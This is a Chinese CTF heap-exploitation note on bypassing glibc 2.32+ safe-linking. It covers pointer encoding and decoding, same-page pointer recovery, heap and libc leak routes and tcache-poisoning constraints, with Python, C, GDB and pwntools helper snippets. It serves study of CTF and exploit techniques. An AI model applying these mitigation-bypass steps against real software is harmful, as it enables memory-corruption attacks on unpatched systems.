---
id: glibc-safe-linking-bypass
title: "glibc 2.32+ safe-linking：PROTECT_PTR 编解码、同页逆推与堆地址泄露"
category: 02-Pwn
subcategory: heap
summary: "解析 2.32+ tcache/fastbin 指针编码，给出同页逆推与泄漏利用条件。"
glibc_versions: [">=2.32", "<=2.39"]
arch: [amd64]
platform: [linux]
primitives: [uaf, oob-write, heap-leak]
provides: [safe-linking-encode, safe-linking-decode, heap-leak]
mitigations_bypass: [safe-linking]
reliability: medium
verified_on: []
tags: [glibc-2.32, glibc-2.35, glibc-2.39, safe-linking, protect-ptr, reveal-ptr, heap-leak, tcache, fastbin, page-offset]
sources:
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.32/tcache_poisoning.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.32/decrypt_safe_linking.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.32/safe_link_double_protect.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.35/tcache_poisoning.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.39/tcache_poisoning.c"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/libc-heap/tcache-bin-attack.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

| 版本 | 机制 | 适用对象 | 后续影响 |
|---|---|---|---|
| < 2.32 | 无 safe-linking | — | tcache/fastbin 中 `next`/`fd` 可直接写裸地址 |
| 2.32 | 引入 `PROTECT_PTR` / `REVEAL_PTR` 与返回块对齐检查（本地 PoC 来源 a1a486d） | `tcache_entry.next`、fastbin `fd`（单链表指针） | 需要 heap 页号或同页逆推；直接裸地址投毒失效 |
| 2.33 | 同 2.32 | 同上 | key 仍是 tcache 元数据指针；House of Io 可用 |
| 2.34–2.39 | safe-linking 规则不变；tcache key 语义与终点符号有变化，但不把编码扩展到 unsorted/small/large 的 `fd`/`bk` | 仍是 tcache/fastbin 两条单链表 | 2.34+ 不要再把 `__malloc_hook`/`__free_hook` 当默认终点；双链表仍靠完整性检查 |

**源码级编解码定义**

```c
/* malloc/malloc.c 中的语义示意；pos 必须是存放 ptr 的那个字段的地址 */
#define PROTECT_PTR(pos, ptr) ((__typeof__(ptr))(((size_t)(pos) >> 12) ^ (size_t)(ptr)))
#define REVEAL_PTR(ptr) PROTECT_PTR(&ptr, ptr)
```

- 编码：`stored = target ^ (pos >> 12)`；解码：`target = stored ^ (pos >> 12)`。
- tcache：`pos = &e->next = e`（用户指针本身）；fastbin：`pos = &victim->fd`（同样等于 chunk+0x10 = 用户指针）。写成 chunk 头（用户指针 - 0x10）会把密钥页号算错。
- **不受 safe-linking 保护**：`tcache->entries[]`/`counts[]` 这类元数据头（2.32–2.39 的本地 PoC 仍可直接改）、unsorted/small/large 的 `fd`/`bk` 与 `fd_nextsize`/`bk_nextsize`、tcache 第二字 `key`。
- **对齐魔数**：`MALLOC_ALIGNMENT=0x10`（amd64），2.32+ 返回 tcache/fastbin 块前检查 `aligned_OK(address)`；非法时通常报 `malloc(): unaligned tcache chunk detected` 或 `malloc(): unaligned fastbin chunk detected`。
- 2.32–2.39 的 tcache 头部和 fastbin 头指针都由 `_int_free`/`tcache_put`/`tcache_get` 使用 `REVEAL_PTR`/`PROTECT_PTR`，不要混入 2.31 的裸指针写法。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **必须知道字段地址的页号**：编码密钥是 `pos >> 12`（页大小 0x1000），不是 `target >> 12`，也不是 `heap_base >> 12` 的模糊值。若 `pos` 在堆页 A、target 在页 B，编码时需要的是页 A 的页号；同页逆推能省掉泄漏正是因为两页号相等。
2. **单页逆推条件**：`target` 与存放密文的 `pos` 位于同一 0x1000 页、目标为规范用户地址且低 12 位偏移已对齐/已知时，`c = p ^ (p>>12)` 可从高位向低位逐 12 位迭代求解。how2heap 的 `decrypt_safe_linking.c` 是无独立 heap leak 的特例；跨页只能额外知道页差/页号，或回到正常泄漏路线。
3. **典型泄漏路线**：
   - UAF 读已释放 tcache chunk，得到编码的 `next`；同页目标用单页逆推，否则需要另一个 raw heap 指针（如 tcache metadata 未被保护的 `entries[idx]`、或 unsorted 双链中指向另一堆块的 `fd`/`bk`）。
   - unsorted bin 的 fd/bk 泄漏主要给 libc（`main_arena+0x58`，x86_64 默认），不是 safe-linking 密钥；只有两个以上 unsorted chunk 时，单链字段才可同时带出堆地址。
   - 2.29–2.33 的 tcache `key` 字段就是 tcache 元数据指针，可直接泄 heap；2.34 起 key 语义改变，House of Io 不再适用（见本地 how2heap 2.31 注释与 2.34 目录缺该文件）。
4. **重复保护不能无脑做**：`(p ^ k) ^ k = p` 只有在两次使用的密钥相同（通常两个字段处于同一页且字段地址页号一致）时成立；否则结果仍是随机的。how2heap `safe_link_double_protect.c` 依赖控制 tcache metadata 与对齐地址，把已保护值放进同页的另一 tcache 字段。若只有单字节写，LSB 含 4 位随机性，通常需要 4-bit 暴力（约 1/16）或整数自增等避开猜测的原语。
5. **目标形态**：用在 tcache poisoning 时，目标需 16 字节对齐且可读；要真正任意写还必须可写，并保证第二次取块后不会访问非法 `next`。`tcache_get` 只检查对齐，不检查目标 `size` 字段；fastbin 路径则还要通过 `fastbin_index(chunksize(victim)) == idx` 检查。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```python
# safe_linking.py：编码/解码 + 同页逆推（64 位，目标 16 字节对齐）
MASK64 = (1 << 64) - 1

def protect(pos: int, ptr: int) -> int:
    return (ptr ^ (pos >> 12)) & MASK64

def reveal(pos: int, stored: int) -> int:
    return (stored ^ (pos >> 12)) & MASK64

def decrypt_same_page(cipher: int) -> int:
    """how2heap decrypt_safe_linking 的 64 位版本；要求密文指针与存放字段同 4KB 页。"""
    cipher &= MASK64
    key = 0
    plain = 0
    for i in range(1, 6):
        bits = max(0, 64 - 12 * i)
        plain = ((cipher ^ key) >> bits) << bits
        key = plain >> 12
    return plain & MASK64

# 自检：a、b 同页时，cipher 由 b 存 a；无需 b 的地址即可还原 a
page = 0x555555559000
a = page + 0x2a0
b = page + 0x2d0
c = protect(b, a)
assert reveal(b, c) == a
assert decrypt_same_page(c) == a
print(hex(c), hex(decrypt_same_page(c)))
```

```c
/* verify_safe_link.c: 在 2.32+ 上观察 tcache 编码；编译 -O0 -g */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
int main(void) {
    setbuf(stdout, NULL);
    void *a = malloc(0x20);
    void *b = malloc(0x20);
    malloc(0x10);                    /* 防合并 */
    free(a); free(b);                /* tcache: b -> a */
    printf("a=%p b=%p stored_at_b=%#lx\n", a, b, *(unsigned long *)b);
    printf("reveal(b, stored)=%#lx\n", *(unsigned long *)b ^ ((uintptr_t)b >> 12));
    return 0;
}
```

```bash
# GDB：验证密文、字段页号和同页条件
gdb -q ./verify_safe_link
(gdb) break main
(gdb) run
(gdb) next
(gdb) p/x (unsigned long)b
(gdb) p/x (unsigned long)b >> 12
(gdb) x/gx b
(gdb) p/x *(unsigned long*)b ^ ((unsigned long)b >> 12)
# 若 a、b 跨 0x1000 页，单页逆推的假设不成立，需改用真实泄漏或已知页差
```

```python
# pwntools 泄漏接入：main_arena 偏移必须从匹配 libc 提取，不能用固定例子
from pwn import ELF
libc = ELF("./libc.so.6", checksec=False)
base = leak_main_arena_bins - libc.sym["main_arena"] - 0x58
print("libc base:", hex(base))
# 例如后续要把 b->next 指向 libc 目标：stored = target ^ (b >> 12)
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

1. **`pos` 少减/多加 0x10**：把 chunk 头当 `next` 字段地址，编码后解码得到乱码页地址。tcache 用用户指针本身作 `pos`，fastbin 用 `&victim->fd`；用 GDB 对 `(b>>12)` 与 `*(b)` 做一次往返验证。
2. **误用同页逆推**：两个 chunk 跨页时仍调用 `decrypt_same_page()`，得到规范但错误的地址。先确认分配的连续块是否跨页，必要时增加 padding 把 `pos`/target 放到同一页；跨页时改用 raw heap leak 或已知页号。
3. **只覆盖低字节导致 ASLR 4-bit 猜测**：部分写常出现 1/16 命中率。优先利用已有整数写/相对写；需要部署时按 16 次以内稳健重试，并保留失败探测（进程是否崩溃）。
4. **把双链表 `/metadata` 也按单链表解码**：unsorted/small/large 的 `fd`/`bk` 和 tcache 的 `entries[]` 头不是 safe-linking 格式，错误解码会把正常泄漏变成假地址；按字段逐类识别。
5. **目标未对齐或只读**：2.32+ 在取块时拒绝非 16 字节对齐地址；只读页在 payload 写入时崩溃。修改目标为对齐的可写对象（栈/bss/可控结构），或选择本身满足对齐的 libc 对象。
